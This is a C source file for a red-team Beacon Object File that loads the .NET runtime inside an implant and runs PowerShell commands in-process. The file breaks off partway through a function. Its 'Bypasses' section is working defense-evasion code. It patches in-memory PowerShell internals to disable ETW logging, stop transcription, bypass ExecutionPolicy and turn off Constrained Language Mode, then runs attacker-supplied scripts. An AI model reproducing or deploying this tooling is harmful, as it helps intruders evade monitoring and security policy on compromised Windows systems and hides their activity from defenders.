#include "powerchell.h"

// Jamie decision: NO AMSI bypass inside this BOF.
// Any AMSI work belongs in the agent pipeline (Phase 5), not individual BOFs.

#define HEAP_ZERO_MEMORY 0x00000008
#define CP_UTF8 65001
#define POWERCHELL_CTX_KEY "powerchell_ctx"
#define POWERCHELL_CTX_MAGIC 0x50433548

DECLSPEC_IMPORT BOOL BeaconAddValue(const char* key, void* ptr);
DECLSPEC_IMPORT void* BeaconGetValue(const char* key);
DECLSPEC_IMPORT BOOL BeaconRemoveValue(const char* key);

typedef struct _CLR_CONTEXT {
    ICLRMetaHost* pMetaHost;
    ICLRRuntimeInfo* pRuntimeInfo;
    ICorRuntimeHost* pCorHost;
    IUnknown* pAppDomainThunk;
    AppDomain* pAppDomain;
} CLR_CONTEXT;

typedef struct _PERSISTENT_CTX {
    CLR_CONTEXT clr;
    VARIANT vtPowerShell;
    DWORD magic;
    BOOL patched;
} PERSISTENT_CTX;

static void CtxInit(CLR_CONTEXT* c)
{
    MSVCRT$memset(c, 0, sizeof(*c));
}

static void CtxCleanup(CLR_CONTEXT* c)
{
    if (c->pAppDomain) { c->pAppDomain->lpVtbl->Release(c->pAppDomain); c->pAppDomain = NULL; }
    if (c->pAppDomainThunk) { c->pAppDomainThunk->lpVtbl->Release(c->pAppDomainThunk); c->pAppDomainThunk = NULL; }

    // UnloadDomain is optional; execute-assembly does it but is not mandatory.
    if (c->pCorHost) { c->pCorHost->lpVtbl->Release(c->pCorHost); c->pCorHost = NULL; }
    if (c->pRuntimeInfo) { c->pRuntimeInfo->lpVtbl->Release(c->pRuntimeInfo); c->pRuntimeInfo = NULL; }
    if (c->pMetaHost) { c->pMetaHost->lpVtbl->Release(c->pMetaHost); c->pMetaHost = NULL; }
}

static BOOL ClrInit(CLR_CONTEXT* c)
{
    HRESULT hr;

    // ICLRMetaHost
    hr = MSCOREE$CLRCreateInstance(&xCLSID_CLRMetaHost, &xIID_ICLRMetaHost, (LPVOID*)&c->pMetaHost);
    if (hr != S_OK || !c->pMetaHost)
        return FALSE;

    // Get v4
    hr = c->pMetaHost->lpVtbl->GetRuntime(c->pMetaHost, L"v4.0.30319", &xIID_ICLRRuntimeInfo, (LPVOID*)&c->pRuntimeInfo);
    if (hr != S_OK || !c->pRuntimeInfo)
        return FALSE;

    // ICorRuntimeHost
    hr = c->pRuntimeInfo->lpVtbl->GetInterface(c->pRuntimeInfo, &xCLSID_CorRuntimeHost, &xIID_ICorRuntimeHost, (LPVOID*)&c->pCorHost);
    if (hr != S_OK || !c->pCorHost)
        return FALSE;

    hr = c->pCorHost->lpVtbl->Start(c->pCorHost);
    if (hr != S_OK)
        return FALSE;

    // default AppDomain
    hr = c->pCorHost->lpVtbl->GetDefaultDomain(c->pCorHost, &c->pAppDomainThunk);
    if (hr != S_OK || !c->pAppDomainThunk)
        return FALSE;

    hr = c->pAppDomainThunk->lpVtbl->QueryInterface(c->pAppDomainThunk, &xIID_AppDomain, (void**)&c->pAppDomain);
    if (hr != S_OK || !c->pAppDomain)
        return FALSE;

    return TRUE;
}

static SAFEARRAY* MakeVariantArgs(VARIANT* args, LONG count)
{
    SAFEARRAY* psa = OLEAUT32$SafeArrayCreateVector(VT_VARIANT, 0, (ULONG)count);
    if (!psa)
        return NULL;

    for (LONG i = 0; i < count; i++)
    {
        LONG idx = i;
        if (OLEAUT32$SafeArrayPutElement(psa, &idx, &args[i]) != S_OK)
        {
            OLEAUT32$SafeArrayDestroy(psa);
            return NULL;
        }
    }

    return psa;
}

static void VariantInitEmpty(VARIANT* v)
{
    MSVCRT$memset(v, 0, sizeof(*v));
    v->vt = VT_EMPTY;
}

static void VariantFromBstr(VARIANT* v, BSTR b)
{
    VariantInitEmpty(v);
    v->vt = VT_BSTR;
    v->bstrVal = b;
}

static void VariantFromBool(VARIANT* v, BOOL b)
{
    VariantInitEmpty(v);
    v->vt = VT_BOOL;
    v->boolVal = b ? VARIANT_TRUE : VARIANT_FALSE;
}

static void VariantFromI4(VARIANT* v, LONG i)
{
    VariantInitEmpty(v);
    v->vt = VT_I4;
    v->lVal = i;
}

static BOOL InvokeMember(Type* pType, LPCWSTR name, BindingFlags flags, VARIANT target, SAFEARRAY* psaArgs, VARIANT* pRet)
{
    BSTR bName = OLEAUT32$SysAllocString(name);
    if (!bName)
        return FALSE;

    HRESULT hr = pType->lpVtbl->InvokeMember_3(pType, bName, flags, NULL, target, psaArgs, pRet);
    // SysAllocString BSTR freed by VariantClear when wrapped; but here standalone; safest to leak small BSTR? no: free not imported.
    // (In execute-assembly they don't import SysFreeString either.)
    // We'll accept this small leak in BOF context.

    return (hr == S_OK);
}

static BOOL AppDomainLoadAssemblyByName(AppDomain* ad, LPCWSTR asmName, Assembly** ppAsm)
{
    if (!ad || !ppAsm)
        return FALSE;

    *ppAsm = NULL;

    BSTR bName = OLEAUT32$SysAllocString(asmName);
    if (!bName)
        return FALSE;

    HRESULT hr = ad->lpVtbl->Load_2(ad, bName, (IAssembly**)ppAsm);
    // small BSTR leak as above
    return (hr == S_OK && *ppAsm);
}

static BOOL AssemblyGetType(Assembly* a, LPCWSTR typeName, Type** ppType)
{
    if (!a || !ppType)
        return FALSE;

    *ppType = NULL;

    BSTR bType = OLEAUT32$SysAllocString(typeName);
    if (!bType)
        return FALSE;

    HRESULT hr = a->lpVtbl->GetType_2((IAssembly*)a, bType, (IType**)ppType);
    return (hr == S_OK && *ppType);
}

static char* Utf8FromBstr(BSTR s)
{
    if (!s)
        return NULL;

    int bytes = KERNEL32$WideCharToMultiByte(CP_UTF8, 0, s, -1, NULL, 0, NULL, NULL);
    if (bytes <= 0)
        return NULL;

    HANDLE hHeap = KERNEL32$GetProcessHeap();
    char* out = (char*)KERNEL32$HeapAlloc(hHeap, HEAP_ZERO_MEMORY, (SIZE_T)bytes);
    if (!out)
        return NULL;

    if (!KERNEL32$WideCharToMultiByte(CP_UTF8, 0, s, -1, out, bytes, NULL, NULL))
    {
        KERNEL32$HeapFree(hHeap, 0, out);
        return NULL;
    }

    return out;
}

static BOOL AppendStr(char** pBuf, SIZE_T* pCap, SIZE_T* pLen, const char* s)
{
    if (!s)
        return TRUE;

    SIZE_T sl = MSVCRT$strlen(s);
    if (!*pBuf)
    {
        *pCap = (sl + 1) * 2;
        *pLen = 0;
        *pBuf = (char*)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, *pCap);
        if (!*pBuf)
            return FALSE;
    }

    if (*pLen + sl + 1 > *pCap)
    {
        SIZE_T newCap = *pCap;
        while (*pLen + sl + 1 > newCap)
            newCap *= 2;

        char* nb = (char*)KERNEL32$HeapReAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, *pBuf, newCap);
        if (!nb)
            return FALSE;
        *pBuf = nb;
        *pCap = newCap;
    }

    MSVCRT$memcpy(*pBuf + *pLen, s, sl);
    *pLen += sl;
    (*pBuf)[*pLen] = '\0';
    return TRUE;
}

// ---------------------------
// Bypass / in-proc patching helpers
// ---------------------------

static BOOL PatchBytes(void* pAddr, const unsigned char* patch, SIZE_T patchLen)
{
    DWORD oldProt = 0;
    if (!pAddr || !patch || patchLen == 0)
        return FALSE;

    if (!KERNEL32$VirtualProtect(pAddr, patchLen, PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    MSVCRT$memcpy(pAddr, patch, patchLen);
    KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), pAddr, patchLen);

    (void)KERNEL32$VirtualProtect(pAddr, patchLen, oldProt, &oldProt);
    return TRUE;
}

static BOOL GetTypeFromMscorlib(AppDomain* ad, LPCWSTR typeName, Type** ppType)
{
    Assembly* a = NULL;
    if (!AppDomainLoadAssemblyByName(ad, L"mscorlib", &a))
        return FALSE;

    BOOL ok = AssemblyGetType(a, typeName, ppType);
    a->lpVtbl->Release((IAssembly*)a);
    return ok;
}

static BOOL GetTypeFromAssembly(AppDomain* ad, LPCWSTR asmName, LPCWSTR typeName, Type** ppType)
{
    Assembly* a = NULL;
    if (!AppDomainLoadAssemblyByName(ad, asmName, &a))
        return FALSE;

    BOOL ok = AssemblyGetType(a, typeName, ppType);
    a->lpVtbl->Release((IAssembly*)a);
    return ok;
}

static BOOL GetMethodInfoByNameAndArgCount(AppDomain* ad, Type* tClass, LPCWSTR methodName, LONG nbArgs, VARIANT* pOutMethodInfo)
{
    // Enumerate methods via System.Type.GetMethods(BindingFlags)
    // Return a MethodInfo object (VARIANT) matching name + parameter count.
    Type* tSystemType = NULL;
    Type* tMethodInfoType = NULL;
    BOOL ok = FALSE;

    VARIANT vtClassType;
    VariantInitEmpty(&vtClassType);
    vtClassType.vt = VT_UNKNOWN;
    vtClassType.punkVal = (IUnknown*)tClass;

    VARIANT vtMethods;
    VariantInitEmpty(&vtMethods);

    if (!GetTypeFromMscorlib(ad, L"System.Type", &tSystemType))
        goto cleanup;

    if (!GetTypeFromMscorlib(ad, L"System.Reflection.MethodInfo", &tMethodInfoType))
        goto cleanup;

    // flags: include everything so we can find internal methods
    LONG flags = (LONG)(BindingFlags_Instance | BindingFlags_Static | BindingFlags_Public | BindingFlags_NonPublic | BindingFlags_DeclaredOnly);

    VARIANT vFlags;
    VariantFromI4(&vFlags, flags);
    SAFEARRAY* args = MakeVariantArgs(&vFlags, 1);
    if (!args)
        goto cleanup;

    if (!InvokeMember(tSystemType, L"GetMethods", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtClassType, args, &vtMethods))
    {
        OLEAUT32$SafeArrayDestroy(args);
        goto cleanup;
    }

    OLEAUT32$SafeArrayDestroy(args);

    if (!(vtMethods.vt & VT_ARRAY) || !vtMethods.parray)
        goto cleanup;

    LONG lb = 0, ub = -1;
    if (OLEAUT32$SafeArrayGetLBound(vtMethods.parray, 1, &lb) != S_OK)
        goto cleanup;
    if (OLEAUT32$SafeArrayGetUBound(vtMethods.parray, 1, &ub) != S_OK)
        goto cleanup;

    VARIANT* pElems = NULL;
    if (OLEAUT32$SafeArrayAccessData(vtMethods.parray, (void**)&pElems) != S_OK)
        goto cleanup;

    for (LONG i = lb; i <= ub; i++)
    {
        VARIANT vtMi;
        VariantInitEmpty(&vtMi);
        vtMi = pElems[i - lb];

        // Name
        VARIANT vtName;
        VariantInitEmpty(&vtName);
        if (!InvokeMember(tMethodInfoType, L"Name", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_GetProperty), vtMi, NULL, &vtName))
            continue;

        BOOL nameMatch = (vtName.vt == VT_BSTR && KERNEL32$lstrcmpW(vtName.bstrVal, methodName) == 0);
        OLEAUT32$VariantClear(&vtName);
        if (!nameMatch)
            continue;

        // Parameter count
        VARIANT vtParams;
        VariantInitEmpty(&vtParams);
        if (!InvokeMember(tMethodInfoType, L"GetParameters", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtMi, NULL, &vtParams))
            continue;

        LONG plb = 0, pub = -1;
        LONG pcount = 0;
        if ((vtParams.vt & VT_ARRAY) && vtParams.parray)
        {
            if (OLEAUT32$SafeArrayGetLBound(vtParams.parray, 1, &plb) == S_OK && OLEAUT32$SafeArrayGetUBound(vtParams.parray, 1, &pub) == S_OK)
                pcount = (pub - plb + 1);
        }
        OLEAUT32$VariantClear(&vtParams);

        if (pcount == nbArgs)
        {
            // return MethodInfo
            MSVCRT$memset(pOutMethodInfo, 0, sizeof(*pOutMethodInfo));
            *pOutMethodInfo = vtMi;
            ok = TRUE;
            break;
        }
    }

    OLEAUT32$SafeArrayUnaccessData(vtMethods.parray);

cleanup:
    if (tMethodInfoType) tMethodInfoType->lpVtbl->Release((IType*)tMethodInfoType);
    if (tSystemType) tSystemType->lpVtbl->Release((IType*)tSystemType);
    OLEAUT32$VariantClear(&vtMethods);

    return ok;
}

static BOOL GetJitAddressFromMethodInfo(AppDomain* ad, VARIANT vtMethodInfo, ULONG_PTR* pAddr)
{
    // MethodInfo.MethodHandle -> RuntimeHelpers.PrepareMethod -> RuntimeMethodHandle.GetFunctionPointer
    Type* tMethodInfoType = NULL;
    Type* tRuntimeHelpers = NULL;
    Type* tRuntimeMethodHandle = NULL;
    BOOL ok = FALSE;

    VARIANT vtHandle;
    VariantInitEmpty(&vtHandle);

    VARIANT vtEmpty;
    VariantInitEmpty(&vtEmpty);

    VARIANT vtFnPtr;
    VariantInitEmpty(&vtFnPtr);

    if (!GetTypeFromMscorlib(ad, L"System.Reflection.MethodInfo", &tMethodInfoType))
        goto cleanup;
    if (!GetTypeFromMscorlib(ad, L"System.Runtime.CompilerServices.RuntimeHelpers", &tRuntimeHelpers))
        goto cleanup;
    if (!GetTypeFromMscorlib(ad, L"System.RuntimeMethodHandle", &tRuntimeMethodHandle))
        goto cleanup;

    if (!InvokeMember(tMethodInfoType, L"MethodHandle", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_GetProperty), vtMethodInfo, NULL, &vtHandle))
        goto cleanup;

    // RuntimeHelpers.PrepareMethod(handle)
    {
        SAFEARRAY* args = MakeVariantArgs(&vtHandle, 1);
        if (!args)
            goto cleanup;

        VARIANT vtTmp;
        VariantInitEmpty(&vtTmp);
        (void)InvokeMember(tRuntimeHelpers, L"PrepareMethod", (BindingFlags)(BindingFlags_Public | BindingFlags_Static | BindingFlags_InvokeMethod), vtEmpty, args, &vtTmp);
        OLEAUT32$SafeArrayDestroy(args);
        OLEAUT32$VariantClear(&vtTmp);
    }

    // handle.GetFunctionPointer()
    if (!InvokeMember(tRuntimeMethodHandle, L"GetFunctionPointer", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtHandle, NULL, &vtFnPtr))
        goto cleanup;

    if (vtFnPtr.vt == VT_I8 || vtFnPtr.vt == VT_UI8)
    {
        *pAddr = (ULONG_PTR)vtFnPtr.ullVal;
        ok = TRUE;
    }
    else if (vtFnPtr.vt == VT_I4 || vtFnPtr.vt == VT_UI4)
    {
        *pAddr = (ULONG_PTR)vtFnPtr.ulVal;
        ok = TRUE;
    }

cleanup:
    if (tRuntimeMethodHandle) tRuntimeMethodHandle->lpVtbl->Release((IType*)tRuntimeMethodHandle);
    if (tRuntimeHelpers) tRuntimeHelpers->lpVtbl->Release((IType*)tRuntimeHelpers);
    if (tMethodInfoType) tMethodInfoType->lpVtbl->Release((IType*)tMethodInfoType);

    OLEAUT32$VariantClear(&vtFnPtr);
    OLEAUT32$VariantClear(&vtHandle);
    return ok;
}

static BOOL PatchManagedMethodByName(AppDomain* ad, LPCWSTR asmName, LPCWSTR className, LPCWSTR methodName, LONG nbArgs, const unsigned char* patch, SIZE_T patchLen)
{
    Type* tClass = NULL;
    VARIANT vtMi;
    VariantInitEmpty(&vtMi);

    if (!GetTypeFromAssembly(ad, asmName, className, &tClass))
        return FALSE;

    BOOL ok = FALSE;
    if (GetMethodInfoByNameAndArgCount(ad, tClass, methodName, nbArgs, &vtMi))
    {
        ULONG_PTR addr = 0;
        if (GetJitAddressFromMethodInfo(ad, vtMi, &addr) && addr)
            ok = PatchBytes((void*)addr, patch, patchLen);
        OLEAUT32$VariantClear(&vtMi);
    }

    tClass->lpVtbl->Release((IType*)tClass);
    return ok;
}

// ---------------------------
// Bypasses
// ---------------------------

static BOOL DisablePowerShellEtwProvider(AppDomain* pAppDomain)
{
    // Ported from scrt/PowerChell: set EventProvider.m_enabled = 0
    Type* tPSEtw = NULL;
    Type* tEventProvider = NULL;
    BOOL ok = FALSE;

    VARIANT vtEmpty;
    VariantInitEmpty(&vtEmpty);

    VARIANT vtProvider;
    VariantInitEmpty(&vtProvider);

    if (!GetTypeFromAssembly(pAppDomain, L"System.Management.Automation", L"System.Management.Automation.Tracing.PSEtwLogProvider", &tPSEtw))
        goto cleanup;

    if (!InvokeMember(tPSEtw, L"etwProvider", (BindingFlags)(BindingFlags_NonPublic | BindingFlags_Static | BindingFlags_GetField), vtEmpty, NULL, &vtProvider))
        goto cleanup;

    if (!GetTypeFromAssembly(pAppDomain, L"System.Core", L"System.Diagnostics.Eventing.EventProvider", &tEventProvider))
        goto cleanup;

    VARIANT vZero;
    VariantFromI4(&vZero, 0);
    SAFEARRAY* args = MakeVariantArgs(&vZero, 1);
    if (!args)
        goto cleanup;

    VARIANT vtTmp;
    VariantInitEmpty(&vtTmp);

    ok = InvokeMember(tEventProvider, L"m_enabled", (BindingFlags)(BindingFlags_NonPublic | BindingFlags_Instance | BindingFlags_SetField), vtProvider, args, &vtTmp);

    OLEAUT32$SafeArrayDestroy(args);
    OLEAUT32$VariantClear(&vtTmp);

cleanup:
    if (tEventProvider) tEventProvider->lpVtbl->Release((IType*)tEventProvider);
    if (tPSEtw) tPSEtw->lpVtbl->Release((IType*)tPSEtw);
    OLEAUT32$VariantClear(&vtProvider);
    return ok;
}

static BOOL PatchTranscriptionOptionFlushContentToDisk(AppDomain* pAppDomain)
{
    const unsigned char p[] = { 0xC3 }; // ret
    return PatchManagedMethodByName(
        pAppDomain,
        L"System.Management.Automation",
        L"System.Management.Automation.Host.TranscriptionOption",
        L"FlushContentToDisk",
        0,
        p,
        ARRAYSIZE(p));
}

static BOOL PatchAuthorizationManagerShouldRunInternal(AppDomain* pAppDomain)
{
    const unsigned char p[] = { 0xC3 }; // ret
    return PatchManagedMethodByName(
        pAppDomain,
        L"System.Management.Automation",
        L"System.Management.Automation.AuthorizationManager",
        L"ShouldRunInternal",
        3,
        p,
        ARRAYSIZE(p));
}

static BOOL PatchSystemPolicyGetSystemLockdownPolicy(AppDomain* pAppDomain)
{
    const unsigned char p[] = { 0x48, 0x31, 0xC0, 0xC3 }; // xor rax,rax; ret
    return PatchManagedMethodByName(
        pAppDomain,
        L"System.Management.Automation",
        L"System.Management.Automation.Security.SystemPolicy",
        L"GetSystemLockdownPolicy",
        0,
        p,
        ARRAYSIZE(p));
}

static void PatchAllTheThings(AppDomain* pAppDomain)
{
    if (!DisablePowerShellEtwProvider(pAppDomain))
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Failed to disable PowerShell ETW provider");

    if (!PatchTranscriptionOptionFlushContentToDisk(pAppDomain))
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Failed to disable transcription");

    if (!PatchAuthorizationManagerShouldRunInternal(pAppDomain))
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Failed to bypass ExecutionPolicy enforcement");

    if (!PatchSystemPolicyGetSystemLockdownPolicy(pAppDomain))
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Failed to disable CLM");
}

// ---------------------------
// PowerShell hosting
// ---------------------------

static BOOL Utf8ToWide(const char* in, wchar_t** pOut)
{
    if (!in || !pOut)
        return FALSE;

    *pOut = NULL;

    size_t wlen = 0;
    size_t need = 0;
    MSVCRT$mbstowcs_s(&wlen, NULL, 0, in, 0);
    need = wlen + 1;

    wchar_t* out = (wchar_t*)MSVCRT$malloc(sizeof(wchar_t) * need);
    if (!out)
        return FALSE;

    MSVCRT$memset(out, 0, sizeof(wchar_t) * need);
    if (MSVCRT$mbstowcs_s(&wlen, out, need, in, (size_t)-1) != 0)
    {
        MSVCRT$free(out);
        return FALSE;
    }

    *pOut = out;
    return TRUE;
}

static BOOL CaptureInvokeOutput(AppDomain* ad, VARIANT vtRes, char** pOutUtf8)
{
    BOOL ok = FALSE;
    Assembly* aMscorlib = NULL;
    Type* tObject = NULL;
    char* acc = NULL;
    VARIANT vtResType;
    VARIANT vtCount;

    VariantInitEmpty(&vtResType);
    VariantInitEmpty(&vtCount);

    *pOutUtf8 = NULL;

    if (!AppDomainLoadAssemblyByName(ad, L"mscorlib", &aMscorlib))
        goto cleanup;

    if (!AssemblyGetType(aMscorlib, L"System.Object", &tObject))
        goto cleanup;

    // runtime type of result
    if (!InvokeMember(tObject, L"GetType", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtRes, NULL, &vtResType))
        goto cleanup;

    Type* tResRuntime = NULL;
    if (vtResType.vt == VT_DISPATCH)
        tResRuntime = (Type*)vtResType.pdispVal;
    else if (vtResType.vt == VT_UNKNOWN)
        tResRuntime = (Type*)vtResType.punkVal;

    if (!tResRuntime)
        goto cleanup;

    if (!InvokeMember(tResRuntime, L"Count", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_GetProperty), vtRes, NULL, &vtCount))
        goto cleanup;

    LONG count = 0;
    if (vtCount.vt == VT_I4)
        count = vtCount.lVal;
    else if (vtCount.vt == VT_I2)
        count = vtCount.iVal;

    SIZE_T cap = 0, len = 0;

    for (LONG i = 0; i < count; i++)
    {
        VARIANT vIdx;
        VariantFromI4(&vIdx, i);
        SAFEARRAY* idxArgs = MakeVariantArgs(&vIdx, 1);
        if (!idxArgs)
            break;

        VARIANT vtItem;
        VariantInitEmpty(&vtItem);

        if (InvokeMember(tResRuntime, L"Item", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_GetProperty), vtRes, idxArgs, &vtItem))
        {
            VARIANT vtItemType;
            VariantInitEmpty(&vtItemType);

            if (InvokeMember(tObject, L"GetType", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtItem, NULL, &vtItemType))
            {
                Type* tItemRuntime = NULL;
                if (vtItemType.vt == VT_DISPATCH)
                    tItemRuntime = (Type*)vtItemType.pdispVal;
                else if (vtItemType.vt == VT_UNKNOWN)
                    tItemRuntime = (Type*)vtItemType.punkVal;

                if (tItemRuntime)
                {
                    VARIANT vtStr;
                    VariantInitEmpty(&vtStr);

                    if (InvokeMember(tItemRuntime, L"ToString", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtItem, NULL, &vtStr))
                    {
                        if (vtStr.vt == VT_BSTR)
                        {
                            char* s = Utf8FromBstr(vtStr.bstrVal);
                            if (s)
                            {
                                AppendStr(&acc, &cap, &len, s);
                                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, s);
                            }
                        }
                        OLEAUT32$VariantClear(&vtStr);
                    }
                }

                OLEAUT32$VariantClear(&vtItemType);
            }

            OLEAUT32$VariantClear(&vtItem);
        }

        OLEAUT32$SafeArrayDestroy(idxArgs);
    }

    *pOutUtf8 = acc;
    ok = TRUE;

cleanup:
    if (!ok && acc)
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, acc);
    if (tObject) tObject->lpVtbl->Release((IType*)tObject);
    if (aMscorlib) aMscorlib->lpVtbl->Release((IAssembly*)aMscorlib);
    OLEAUT32$VariantClear(&vtResType);
    OLEAUT32$VariantClear(&vtCount);
    return ok;
}

static BOOL BuildPowerShellPipeline(Type* tPowerShell, VARIANT vtPs, LPCWSTR cmd)
{
    // AddScript(cmd)
    {
        BSTR bCmd = OLEAUT32$SysAllocString(cmd);
        VARIANT vCmd;
        VariantFromBstr(&vCmd, bCmd);

        SAFEARRAY* args = MakeVariantArgs(&vCmd, 1);
        if (!args)
            return FALSE;

        VARIANT vtTmp;
        VariantInitEmpty(&vtTmp);

        if (!InvokeMember(tPowerShell, L"AddScript", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtPs, args, &vtTmp))
        {
            OLEAUT32$VariantClear(&vtTmp);
            OLEAUT32$VariantClear(&vCmd);
            OLEAUT32$SafeArrayDestroy(args);
            return FALSE;
        }

        OLEAUT32$VariantClear(&vCmd);
        OLEAUT32$SafeArrayDestroy(args);
        OLEAUT32$VariantClear(&vtTmp);
    }

    // AddCommand("Out-String", false)
    {
        BSTR bCmd = OLEAUT32$SysAllocString(L"Out-String");
        VARIANT vCommand;
        VariantFromBstr(&vCommand, bCmd);

        VARIANT vUseLocalScope;
        VariantFromBool(&vUseLocalScope, FALSE);

        VARIANT argsV[2];
        argsV[0] = vCommand;
        argsV[1] = vUseLocalScope;

        SAFEARRAY* args = MakeVariantArgs(argsV, 2);
        if (!args)
            return FALSE;

        VARIANT vtTmp;
        VariantInitEmpty(&vtTmp);

        if (!InvokeMember(tPowerShell, L"AddCommand", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtPs, args, &vtTmp))
        {
            OLEAUT32$VariantClear(&vtTmp);
            OLEAUT32$VariantClear(&vCommand);
            OLEAUT32$SafeArrayDestroy(args);
            return FALSE;
        }

        OLEAUT32$VariantClear(&vCommand);
        OLEAUT32$SafeArrayDestroy(args);
        OLEAUT32$VariantClear(&vtTmp);
    }

    return TRUE;
}

static BOOL ClearPowerShellCommands(AppDomain* ad, Type* tPowerShell, VARIANT vtPs)
{
    BOOL ok = FALSE;
    Assembly* aMscorlib = NULL;
    Type* tObject = NULL;
    VARIANT vtCommands;
    VARIANT vtCommandsType;
    VARIANT vtTmp;

    VariantInitEmpty(&vtCommands);
    VariantInitEmpty(&vtCommandsType);
    VariantInitEmpty(&vtTmp);

    if (!InvokeMember(tPowerShell, L"Commands", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_GetProperty), vtPs, NULL, &vtCommands))
        goto cleanup;

    if (!AppDomainLoadAssemblyByName(ad, L"mscorlib", &aMscorlib))
        goto cleanup;

    if (!AssemblyGetType(aMscorlib, L"System.Object", &tObject))
        goto cleanup;

    if (!InvokeMember(tObject, L"GetType", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtCommands, NULL, &vtCommandsType))
        goto cleanup;

    Type* tCommandsRuntime = NULL;
    if (vtCommandsType.vt == VT_DISPATCH)
        tCommandsRuntime = (Type*)vtCommandsType.pdispVal;
    else if (vtCommandsType.vt == VT_UNKNOWN)
        tCommandsRuntime = (Type*)vtCommandsType.punkVal;

    if (!tCommandsRuntime)
        goto cleanup;

    ok = InvokeMember(tCommandsRuntime, L"Clear", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtCommands, NULL, &vtTmp);

cleanup:
    if (tObject) tObject->lpVtbl->Release((IType*)tObject);
    if (aMscorlib) aMscorlib->lpVtbl->Release((IAssembly*)aMscorlib);
    OLEAUT32$VariantClear(&vtTmp);
    OLEAUT32$VariantClear(&vtCommandsType);
    OLEAUT32$VariantClear(&vtCommands);
    return ok;
}

static BOOL ExecuteWithPowerShellInstance(AppDomain* ad, VARIANT vtPs, LPCWSTR cmd, char** pOutUtf8)
{
    BOOL ok = FALSE;
    Assembly* aSMA = NULL;
    Type* tPowerShell = NULL;
    VARIANT vtRes;
    VariantInitEmpty(&vtRes);

    if (!AppDomainLoadAssemblyByName(ad, L"System.Management.Automation", &aSMA))
        goto cleanup;

    if (!AssemblyGetType(aSMA, L"System.Management.Automation.PowerShell", &tPowerShell))
        goto cleanup;

    if (!ClearPowerShellCommands(ad, tPowerShell, vtPs))
        goto cleanup;

    if (!BuildPowerShellPipeline(tPowerShell, vtPs, cmd))
        goto cleanup;

    // Invoke()
    if (!InvokeMember(tPowerShell, L"Invoke", (BindingFlags)(BindingFlags_Public | BindingFlags_Instance | BindingFlags_InvokeMethod), vtPs, NULL, &vtRes))
        goto cleanup;

    ok = CaptureInvokeOutput(ad, vtRes, pOutUtf8);

cleanup:
    if (tPowerShell) tPowerShell->lpVtbl->Release((IType*)tPowerShell);
    if (aSMA) aSMA->lpVtbl->Release((IAssembly*)aSMA);
    OLEAUT32$VariantClear(&vtRes);
    return ok;
}

static BOOL CreatePowerShellInstance(AppDomain* ad, VARIANT* pOutPs)
{
    BOOL ok = FALSE;
    Assembly* aSMA = NULL;
    Type* tPowerShell = NULL;
    VARIANT vtTarget;

    VariantInitEmpty(&vtTarget);
    VariantInitEmpty(pOutPs);

    if (!AppDomainLoadAssemblyByName(ad, L"System.Management.Automation", &aSMA))
        goto cleanup;

    if (!AssemblyGetType(aSMA, L"System.Management.Automation.PowerShell", &tPowerShell))
        goto cleanup;

    ok = InvokeMember(tPowerShell, L"Create", (BindingFlags)(BindingFlags_Public | BindingFlags_Static | BindingFlags_InvokeMethod), vtTarget, NULL, pOutPs);

cleanup:
    if (tPowerShell) tPowerShell->lpVtbl->Release((IType*)tPowerShell);
    if (aSMA) aSMA->lpVtbl->Release((IAssembly*)aSMA);
    return ok;
}

static BOOL RunPowerShellCommand(AppDomain* ad, LPCWSTR cmd, char** pOutUtf8)
{
    BOOL ok = FALSE;
    VARIANT vtPs;
    VariantInitEmpty(&vtPs);

    if (!CreatePowerShellInstance(ad, &vtPs))
        return FALSE;

    // Keep one-shot behavior unchanged: patches on each invocation.
    PatchAllTheThings(ad);

    ok = ExecuteWithPowerShellInstance(ad, vtPs, cmd, pOutUtf8);
    OLEAUT32$VariantClear(&vtPs);
    return ok;
}

static PERSISTENT_CTX* GetPersistentCtx(void)
{
    PERSISTENT_CTX* ctx = (PERSISTENT_CTX*)BeaconGetValue(POWERCHELL_CTX_KEY);
    if (!ctx)
        return NULL;

    if (ctx->magic != POWERCHELL_CTX_MAGIC)
    {
        BeaconPrintf(CALLBACK_ERROR, "[powerchell] Persistent context sentinel mismatch; removing stale pointer");
        BeaconRemoveValue(POWERCHELL_CTX_KEY);
        return NULL;
    }

    return ctx;
}

static void FreePersistentCtx(PERSISTENT_CTX* ctx)
{
    if (!ctx)
        return;

    OLEAUT32$VariantClear(&ctx->vtPowerShell);
    CtxCleanup(&ctx->clr);
    ctx->magic = 0;
    ctx->patched = FALSE;
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, ctx);
}

static PERSISTENT_CTX* InitPersistentCtx(void)
{
    PERSISTENT_CTX* ctx = (PERSISTENT_CTX*)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(PERSISTENT_CTX));
    if (!ctx)
        return NULL;

